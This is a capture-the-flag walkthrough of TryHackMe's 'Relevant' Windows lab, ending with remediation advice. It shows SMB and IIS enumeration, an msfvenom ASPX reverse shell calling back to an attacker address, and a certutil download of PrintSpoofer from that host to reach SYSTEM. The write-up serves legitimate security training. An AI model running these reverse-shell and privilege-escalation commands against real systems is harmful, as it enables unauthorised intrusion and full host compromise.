# Relevant — TryHackMe Walkthrough

A walkthrough of the **Relevant** room on TryHackMe, covering Windows network reconnaissance, IIS enumeration, SMB share discovery, Base64-encoded credential recovery, exploitation through a writable SMB share, and Windows privilege escalation using **SeImpersonatePrivilege** with PrintSpoofer.

The target is a Windows Server 2016 host exposing IIS and SMB services. Nmap identifies IIS 10.0 on ports `80` and `49663`, along with SMB/NetBIOS and RDP. Web enumeration finds little of interest under `/aspnet_client/`, but identifies the `nt4wrksv` share. Connecting to that share reveals `passwords.txt`, which contains Base64-encoded account information. The report decodes two account entries and attempts SMB/RDP authentication; those attempts do not provide a working interactive login.

The writable `nt4wrksv` share provides the initial access path. The report generates an ASPX reverse-shell payload, uploads it to the share, and triggers it through IIS. The resulting shell runs as `IIS APPPOOL\\DefaultAppPool`. Local enumeration confirms that `SeImpersonatePrivilege` is enabled. The report then transfers and runs PrintSpoofer, obtaining a shell as `NT AUTHORITY\\SYSTEM`.

> **Disclaimer:** This walkthrough is for the intentionally vulnerable TryHackMe lab only. Perform testing only against systems you own or have explicit permission to assess. Target addresses, credentials, callback addresses, payloads, and flags are lab-specific. Credentials and flag values are not repeated in the README text; some may remain visible in the original evidence screenshots.

## Machine Information

| Property | Details |
|---|---|
| Platform | TryHackMe |
| Machine | Relevant |
| Difficulty | Medium |
| Operating System | Windows Server 2016 Standard Evaluation |
| Build | 14393 |
| Machine Type | Windows Boot2Root |
| Primary Services | HTTP (80), SMB (445), RDP (3389), IIS alternate HTTP (49663) |
| Web Server | Microsoft IIS 10.0 |
| SMB Share | `nt4wrksv` |
| Initial Vulnerability | Writable SMB share containing web-accessible content |
| Initial Access | ASPX reverse shell uploaded through SMB |
| Initial User Context | `IIS APPPOOL\\DefaultAppPool` |
| Privilege Escalation | Token impersonation |
| Relevant Privilege | `SeImpersonatePrivilege` |
| Privilege Escalation Tool | PrintSpoofer |
| Final Access | `NT AUTHORITY\\SYSTEM` |

## Scope

The assessment covers the exposed Windows services, IIS enumeration, discovery and access of the `nt4wrksv` SMB share, inspection of the share's password file, Base64 decoding of the recovered account entries, validation attempts against SMB/RDP, upload of an ASPX reverse-shell payload, initial access through IIS, local privilege enumeration, and SYSTEM-level privilege escalation using PrintSpoofer.

## Objectives

- Enumerate exposed TCP ports and identify Windows services.
- Identify IIS 10.0 and its web endpoints.
- Enumerate the web root and identify the `nt4wrksv` path.
- Enumerate SMB shares and access the `nt4wrksv` share.
- Retrieve and inspect `passwords.txt`.
- Decode the Base64-encoded account entries.
- Test the recovered account details against SMB/RDP and record unsuccessful attempts.
- Generate an x64 ASPX reverse-shell payload.
- Upload the ASPX file to the writable SMB share.
- Trigger the payload through the IIS web endpoint.
- Verify the initial IIS application-pool identity.
- Identify the enabled `SeImpersonatePrivilege`.
- Transfer and execute PrintSpoofer.
- Verify SYSTEM-level access and retrieve the root flag.

## Skills & Tools

`Nmap` · `Gobuster` · `IIS` · `SMB Enumeration` · `smbclient` · `Base64` · `Impacket` · `psexec` · `RDP` · `msfvenom` · `ASPX` · `Netcat` · `Certutil` · `Windows Enumeration` · `SeImpersonatePrivilege` · `PrintSpoofer`

## Attack Path

```text
Nmap reconnaissance
        |
        v
Identify Windows Server 2016 and IIS 10.0
        |
        v
Enumerate web endpoints and SMB
        |
        v
Discover nt4wrksv SMB share
        |
        v
Retrieve passwords.txt
        |
        v
Decode Base64 account entries
        |
        v
Attempt SMB/RDP authentication (unsuccessful)
        |
        v
Upload ASPX reverse shell to writable SMB share
        |
        v
Trigger shell through IIS
        |
        v
Initial access: IIS APPPOOL\DefaultAppPool
        |
        v
Enumerate privileges
        |
        v
Identify SeImpersonatePrivilege
        |
        v
Transfer and execute PrintSpoofer
        |
        v
SYSTEM shell
        |
        v
Retrieve root.txt
```

## Walkthrough

### 1. Network Reconnaissance

Start with a full TCP port scan and service/version detection:

```bash
nmap -sC -sV -p- <TARGET_IP>
```

The report identifies a Windows Server 2016 host with IIS 10.0 and several Windows services.

| Port | Service | Observation |
|---|---|---|
| 80 | HTTP | Microsoft IIS 10.0 |
| 135 | MSRPC | Microsoft Windows RPC |
| 139 | NetBIOS-SSN | Windows file and printer sharing |
| 445 | SMB | Microsoft Windows networking |
| 3389 | RDP | Microsoft Remote Desktop |
| 49663 | HTTP | Microsoft IIS 10.0 |
| 49666 | MSRPC | Windows RPC |
| 49669 | MSRPC | Windows RPC |

The scan also identifies the host as `RELEVANT` and reports Windows Server 2016 Standard Evaluation, build `14393`.

![Relevant walkthrough evidence 01](assets/relevant-stage-01.png)

The SMB script output provides additional information about the Windows host and its SMB configuration.

![Relevant walkthrough evidence 02](assets/relevant-stage-02.png)

### 2. Web Directory Enumeration

Enumerate the IIS web endpoint using Gobuster. The report tests the web service on port `49663` with more than one wordlist:

```bash
gobuster dir -u http://<TARGET_IP>:49663/ \
  -w <WORDLIST_PATH>
```

The `/aspnet_client/` directory is discovered, but the report does not find useful content there. Further enumeration identifies the `nt4wrksv` path, which is also exposed as an SMB share.

The key finding is the overlap between the web content path and the SMB share: files placed in the share can be made available through the IIS endpoint.

![Relevant walkthrough evidence 03](assets/relevant-stage-03.png)

The second directory-enumeration result shows the `nt4wrksv` path.

![Relevant walkthrough evidence 04](assets/relevant-stage-04.png)

### 3. Enumerate SMB Shares

List the available SMB shares:

```bash
smbclient -L //<TARGET_IP>/
```

The report identifies four shares:

- `ADMIN$`
- `C$`
- `IPC$`
- `nt4wrksv`

The `nt4wrksv` share is the relevant share for the next stage. The report connects to it and discovers a file named `passwords.txt`.

![Relevant walkthrough evidence 05](assets/relevant-stage-05.png)

Connect to the share and inspect its contents:

```bash
smbclient //<TARGET_IP>/nt4wrksv
```

Within the SMB client:

```text
ls
get passwords.txt
```

The report successfully downloads the file for offline inspection.

![Relevant walkthrough evidence 06](assets/relevant-stage-06.png)

### 4. Decode the Password File

The contents of `passwords.txt` are Base64-encoded. The report decodes the two entries using the terminal:

```bash
echo '<BASE64_VALUE>' | base64 --decode
```

The decoded entries identify two usernames, `Bob` and `Bill`, and corresponding password strings. The recovered credentials are not reproduced in this public README.

Base64 is an encoding format, not encryption. Sensitive account information stored in this form can be recovered by anyone who obtains the file.

![Relevant walkthrough evidence 07](assets/relevant-stage-07.png)

The first decoded account entry is shown in the report:

![Relevant walkthrough evidence 08](assets/relevant-stage-08.png)

The second decoded account entry is shown here:

![Relevant walkthrough evidence 09](assets/relevant-stage-09.png)

### 5. Validate the Recovered Credentials

The report attempts to use the recovered account details with Impacket's `psexec` utility:

```bash
impacket-psexec <USERNAME>:'<PASSWORD>'@<TARGET_IP>
```

The attempts for both `Bob` and `Bill` fail. The report also records that RDP access does not succeed.

These unsuccessful attempts are useful findings: the recovered credentials do not immediately provide an interactive SMB or RDP session. The assessment therefore returns to the writable `nt4wrksv` share as the initial-access route.

![Relevant walkthrough evidence 10](assets/relevant-stage-10.png)

![Relevant walkthrough evidence 11](assets/relevant-stage-11.png)

## Initial Access

### 6. Generate an ASPX Reverse-Shell Payload

The report generates an x64 Windows reverse-shell payload in ASPX format using `msfvenom`. The callback address and port must match the attacking machine's reachable lab VPN address and listener configuration.

The report uses port `9001`:

```bash
msfvenom -p windows/x64/shell_reverse_tcp \
  LHOST=<ATTACKER_IP> LPORT=9001 \
  -f aspx > shell.aspx
```

The generated file is an ASP.NET page intended to execute in the IIS application context.

![Relevant walkthrough evidence 12](assets/relevant-stage-12.png)

### 7. Upload the ASPX File to the SMB Share

Reconnect to the `nt4wrksv` share and upload the generated file:

```text
smbclient //<TARGET_IP>/nt4wrksv
put shell.aspx
ls
```

The report confirms that `shell.aspx` is present in the share alongside `passwords.txt`.

Because the share content is exposed through IIS, the uploaded ASPX file can be requested through the web server.

![Relevant walkthrough evidence 13](assets/relevant-stage-13.png)

### 8. Start a Netcat Listener

Start a listener on the same port configured in the ASPX payload:

```bash
nc -nvlp 9001
```

Keep the listener running while triggering the uploaded page.

![Relevant walkthrough evidence 14](assets/relevant-stage-14.png)

### 9. Trigger the ASPX Payload Through IIS

Browse to the uploaded file through the IIS endpoint:

```text
http://<TARGET_IP>:49663/nt4wrksv/shell.aspx
```

The report shows the browser request to the uploaded ASPX file. When IIS processes the page, the reverse-shell connection is received by the Netcat listener.

![Relevant walkthrough evidence 15](assets/relevant-stage-15.png)

### 10. Verify the Initial Shell

Once the callback arrives, verify the execution identity:

```cmd
whoami
```

The report confirms:

```text
iis apppool\defaultapppool
```

This is the IIS application-pool identity. It provides command execution on the Windows host but does not yet represent administrative or SYSTEM access.

![Relevant walkthrough evidence 16](assets/relevant-stage-16.png)

## Windows Privilege Escalation

### 11. Retrieve the User Flag

The report navigates to Bob's Desktop and reads `user.txt`:

```cmd
cd C:\Users\Bob\Desktop
type user.txt
```

The screenshot on page 6 records the user-flag retrieval. The flag value is left in the original evidence rather than copied into the README text.

![Relevant walkthrough evidence 17](assets/relevant-stage-17.png)

### 12. Enumerate Windows Token Privileges

The report checks the current process privileges:

```cmd
whoami /priv
```

The output shows that `SeImpersonatePrivilege` is enabled.

This privilege can be relevant to Windows privilege-escalation techniques that abuse impersonation-capable services or named-pipe behavior. The report selects PrintSpoofer for the next stage.

![Relevant walkthrough evidence 18](assets/relevant-stage-18.png)

### 13. Host and Transfer PrintSpoofer

The report starts a temporary HTTP server on the attacking machine:

```bash
python3 -m http.server 80
```

It then downloads `PrintSpoofer.exe` to the target using Certutil:

```cmd
certutil.exe -urlcache -split -f http://<ATTACKER_IP>/PrintSpoofer.exe PrintSpoofer.exe
```

The report confirms that the transfer completes successfully.

![Relevant walkthrough evidence 19](assets/relevant-stage-19.png)

![Relevant walkthrough evidence 20](assets/relevant-stage-20.png)

### 14. Execute PrintSpoofer and Verify SYSTEM Access

The report runs PrintSpoofer with a command shell:

```cmd
PrintSpoofer.exe -i -c cmd
```

The tool reports that it found `SeImpersonatePrivilege`, creates a named-pipe listener, and starts a command process. Verify the resulting identity:

```cmd
whoami
```

The report confirms:

```text
nt authority\system
```

This demonstrates successful privilege escalation from the IIS application-pool context to SYSTEM.

![Relevant walkthrough evidence 21](assets/relevant-stage-21.png)

### 15. Retrieve the Root Flag

With SYSTEM-level access, the report navigates to the Administrator Desktop and reads the root flag:

```cmd
cd C:\Users\Administrator\Desktop
type root.txt
```

The final screenshot records the root-flag retrieval.

![Relevant walkthrough evidence 22](assets/relevant-stage-22.png)

## Key Technical Findings

| Finding | Severity | Impact |
|---|---|---|
| IIS content path exposed through `nt4wrksv` | High | Allows files placed in the share to become accessible through the web server |
| SMB share permits file upload | Critical | Enables an attacker to place server-side executable content in a web-accessible location |
| ASPX payload executes in IIS | Critical | Provides remote command execution in the application-pool context |
| `SeImpersonatePrivilege` enabled | High | Creates an opportunity for local privilege escalation when combined with a suitable technique |
| PrintSpoofer obtains SYSTEM context | Critical | Results in full compromise of the Windows host |

## Remediation Recommendations

- Remove anonymous or unnecessary write access to SMB shares.
- Restrict SMB access to trusted administrative systems and users.
- Separate file-sharing directories from web document roots.
- Never allow untrusted users to upload executable ASPX or other server-side content into IIS-served directories.
- Configure IIS upload locations so that script execution is disabled.
- Apply least-privilege permissions to application-pool identities and service accounts.
- Review whether `SeImpersonatePrivilege` is required for the IIS application-pool identity and remove unnecessary privileges where possible.
- Patch and harden Windows Server, IIS, and SMB components.
- Disable SMB guest access where it is not required and enforce appropriate share and NTFS permissions.
- Avoid storing credentials in reversible encodings such as Base64.
- Remove plaintext or encoded credential files from shared directories and rotate any exposed credentials.
- Monitor SMB share changes, suspicious ASPX uploads, and unexpected IIS worker-process child processes.
- Use endpoint detection and response to detect named-pipe abuse and suspicious token impersonation.
- Review local administrative access and investigate persistence after confirmed SYSTEM-level compromise.

## References

- [TryHackMe — Relevant](https://tryhackme.com/room/relevant)
- [Impacket](https://github.com/fortra/impacket)
- [PrintSpoofer](https://github.com/itm4n/PrintSpoofer)
- [Microsoft — SeImpersonatePrivilege](https://learn.microsoft.com/en-us/windows/security/threat-protection/security-policy-settings/impersonate-a-client-after-authentication)
- [Microsoft — IIS Documentation](https://learn.microsoft.com/en-us/iis/)
- [Nmap Reference Guide](https://nmap.org/book/man.html)
- [Gobuster](https://github.com/OJ/gobuster)
- [Metasploit Framework](https://github.com/rapid7/metasploit-framework)

---

*All 22 screenshots are embedded directly in this README using standard Markdown image syntax. Images are stored in `assets/` and follow the original DOCX order: Nmap scan, SMB discovery details, first and second Gobuster results, SMB share listing, `passwords.txt` retrieval, encoded credentials, decoded Bob and Bill entries, failed Impacket authentication attempts, ASPX payload generation, SMB upload, Netcat listener, browser payload trigger, initial IIS application-pool shell, user flag, enabled token privileges, temporary HTTP server, PrintSpoofer transfer, PrintSpoofer execution and SYSTEM verification, and root-flag retrieval. Commands use placeholders for target and callback addresses. The original screenshots may display lab-specific credential and flag values.*
